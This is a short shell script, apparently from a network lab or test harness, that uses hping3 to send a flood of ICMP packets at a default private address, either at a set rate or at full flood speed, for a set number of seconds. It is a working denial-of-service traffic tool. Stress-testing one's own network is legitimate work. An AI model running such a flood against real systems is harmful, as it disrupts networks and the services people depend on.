#!/bin/sh
# ICMP flood (MUST). Usage: icmpflood.sh [seconds] [rate|flood]
SECS=${1:-10}; RATE=${2:-1000}; TARGET=${3:-172.16.0.66}
if [ "$RATE" = "flood" ]; then
  exec timeout "$SECS" hping3 -1 --flood "$TARGET"
fi
exec timeout "$SECS" hping3 -1 -i u$((1000000 / RATE)) "$TARGET"
